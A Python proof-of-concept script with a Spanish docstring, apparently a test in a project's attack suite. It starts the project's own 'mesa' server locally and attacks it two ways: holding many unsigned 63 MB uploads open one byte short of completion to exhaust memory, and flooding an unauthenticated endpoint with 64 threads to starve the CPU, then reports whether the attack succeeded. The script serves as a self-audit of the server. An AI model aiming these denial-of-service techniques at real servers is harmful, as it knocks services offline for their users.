"""Tirar una mesa sin tener ni cuenta: por la memoria y por el procesador.

    pruebas/ataques-31/correr.sh llenar_mesa.py [conexiones]        medio minuto

  1. Memoria. La mesa lee entero lo que le mandan antes de mirar la firma: hasta 64 MB más lo que ocupe un aporte (unos 85 MB con el modelo grande), por conexión, y no hay tope de conexiones.
     Se abren unas cuantas, se manda todo menos el último byte y se deja ahí; con mandar algo cada dos minutos no se corta.
  2. Procesador. GET /cabeza no pide firma ni lleva ritmo, y cada respuesta es una firma nueva hecha en Python, con un solo hilo que valga (GIL).
"""

import http.client
import os
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path

RAIZ = Path(__file__).resolve().parents[2]
RUTAS = [str(RAIZ / "mejora"), str(RAIZ / "mejora" / "enjambre" / "pruebas")]
MESA = """
import sys, time
from pathlib import Path
import relevistas as rv
c, k = rv.crear(Path(sys.argv[1]), relevo={"calla": 30.0, "espera_larga": 300.0}, minutos=30.0)
a = rv.Puesta(c, k)
print(a.puerto, a.mesa.conf["id"], flush=True)
while True:
    time.sleep(1)
"""


def rss(pid):
    return int(next(l for l in Path(f"/proc/{pid}/status").read_text().splitlines() if l.startswith("VmRSS")).split()[1]) // 1024


def pide(puerto, ruta, espera=10.0):
    t = time.monotonic()
    c = http.client.HTTPConnection("127.0.0.1", puerto, timeout=espera)
    try:
        c.request("GET", ruta)
        r = c.getresponse()
        r.read()
        return time.monotonic() - t
    except OSError:
        return None
    finally:
        c.close()


def main():
    n = int(sys.argv[1]) if len(sys.argv) > 1 else 12
    p = subprocess.Popen([sys.executable, "-c", MESA, tempfile.mkdtemp()], stdout=subprocess.PIPE, text=True, env=os.environ | {"PYTHONPATH": os.pathsep.join(RUTAS)})
    try:
        puerto, carrera = p.stdout.readline().split()
        puerto = int(puerto)
        antes, normal = rss(p.pid), pide(puerto, f"/cabeza?c={carrera}&reto=1")
        largo, cs, cortadas = 63 << 20, [], 0
        for _ in range(n):
            c = http.client.HTTPConnection("127.0.0.1", puerto, timeout=60)
            c.putrequest("POST", f"/aporte?c={carrera}")
            c.putheader("Content-Length", str(largo))
            c.endheaders()
            trozo = b"\1" * (1 << 20)
            try:
                for i in range(largo >> 20):
                    c.send(trozo if i < (largo >> 20) - 1 else trozo[:-1])
            except OSError:  # no quiere leerlo
                cortadas += 1
            cs.append(c)
        time.sleep(3)
        con = rss(p.pid)
        print(f"memoria: {n} conexiones de nadie, sin firma: la mesa pasa de {antes} a {con} MB, y ahí se quedan. Para 3 GB hacen falta {round(3000 / max(1, (con - antes) / n))}. A {cortadas} las ha cortado sin leerlas", flush=True)
        for c in cs:
            c.close()
        parar, hechas = threading.Event(), [0]

        def ruido():
            while not parar.is_set():
                if pide(puerto, f"/cabeza?c={carrera}&reto=x", 30.0):
                    hechas[0] += 1
        hs = [threading.Thread(target=ruido, daemon=True) for _ in range(64)]
        for h in hs:
            h.start()
        time.sleep(3)
        t0, h0 = time.monotonic(), hechas[0]
        tardan = [pide(puerto, f"/cabeza?c={carrera}&reto=2") for _ in range(5)]
        por = (hechas[0] - h0) / (time.monotonic() - t0)
        parar.set()
        peor = max(t or 99 for t in tardan)
        print(f"procesador: con 64 peticiones a la vez da {por:.0f} por segundo; a quien pregunta en serio le contesta en {', '.join(f'{t:.2f}' if t else 'nunca' for t in tardan)} s (antes, {normal:.3f} s). "
              f"Las demás mesas y los equipos le dan 3 s, y a los 30 callada votan a otra", flush=True)
        mal = con - antes > 40 * n
        if mal:
            print("CONSEGUIDO: la memoria de una mesa la llena cualquiera" + (", y la deja muda" if peor > 3 else ""))
        return int(mal)
    finally:
        p.kill()


if __name__ == "__main__":
    sys.exit(main())
